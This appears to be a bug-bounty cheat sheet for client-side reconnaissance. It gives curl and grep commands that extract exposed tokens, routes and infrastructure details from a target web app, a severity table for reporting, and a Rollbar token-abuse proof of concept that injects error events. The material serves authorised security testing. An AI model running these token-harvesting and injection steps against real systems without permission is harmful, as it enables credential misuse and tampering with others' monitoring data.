# Client-Side Reconnaissance Quick Reference

## Check Before Scanning (Phase 1.5)

### 1. Config Endpoints
```bash
curl -s https://app.TARGET.com/config.js
curl -s https://app.TARGET.com/env.js
curl -s https://app.TARGET.com/settings.js
```
Signals: `rollbarToken`, `sentryDsn`, `apiKey`, `stripeKey`, `environment`

### 2. Route Enumeration (Rails apps)
```bash
curl -s https://app.TARGET.com/users/sign_in | grep -oP 'data-key="(Routes|Config)\.[^"]+' | sort -u
```
Signals: `/configure/dev_center/`, `/sso/saml`, `/credentials`, S3 config paths

### 3. CSP Header
```bash
curl -sI https://app.TARGET.com | grep -i 'content-security-policy'
```
Signals: S3 bucket names, internal hostnames, `.internal` domains, monitoring services

### 4. Next.js Data
```bash
curl -s https://TARGET.com | grep -oP 'sentry[^"<>]*|buildId[^"<>]*|__NEXT_DATA__'
```
Signals: `sentry-public_key`, build IDs, CMS space IDs (Contentful/Sanity)

### 5. window.SERVER_DATA / window.CONFIG
```bash
curl -s https://app.TARGET.com | grep -oP 'window\.(SERVER_DATA|CONFIG|ENV)\s*=\s*\{[^}]+\}'
```
Signals: Any token, API base URLs, environment markers

## What's Reportable

| Finding | Severity | Notes |
|---------|----------|-------|
| post_client_item monitoring token | Low/High | Error injection confirmed (see Rollbar PoC below). H1 AI checker may upgrade to High (CVSS 7.5) |
| post_server_item monitoring token | Medium | Can read error data, source maps |
| Read-scope monitoring token | High | Access to all error/telemetry data |
| Route enumeration on login page | Low | Helps attackers but alone is not exploitable |
| CSP infrastructure disclosure | Informational | S3 bucket names, internal hosts |
| Sentry DSN without IP restriction | Low | Can flood project with fake errors |

## Rollbar `post_client_item` Token Exploitation PoC

Tokens found in `config.js` with `post_client_item` scope can inject error events. The API endpoint and format matter — `post_client_item` tokens must use the access_token in the JSON body, NOT in headers:

```bash
curl -s -X POST "https://api.rollbar.com/api/1/item/" \
  -H "Content-Type: application/json" \
  -d '{
    "access_token": "<TOKEN>",
    "data": {
      "environment": "production",
      "level": "error",
      "platform": "browser",
      "framework": "browser-js",
      "language": "javascript",
      "body": {
        "trace": {
          "frames": [{
            "filename": "https://app.TARGET.com/static/js/main.js",
            "lineno": 1, "colno": 1, "method": "test"
          }],
          "exception": {
            "class": "Error",
            "message": "Token verification for bug bounty report"
          }
        }
      },
      "request": {"url": "https://app.TARGET.com/", "user_ip": "0.0.0.0"},
      "client": {"javascript": {"browser": "Chrome", "code_version": "test"}},
      "notifier": {"name": "rollbar-browser-js", "version": "2.0"}
    }
  }'
# Success: {"err": 0, "result": {"uuid": "..."}}
# Failure (wrong scope): {"err": 1, "message": "post_server_item scope is required..."}
```

Note: `post_server_item` tokens use `-H "X-Rollbar-Access-Token: <token>"` instead. Always try both formats if the scope is unknown.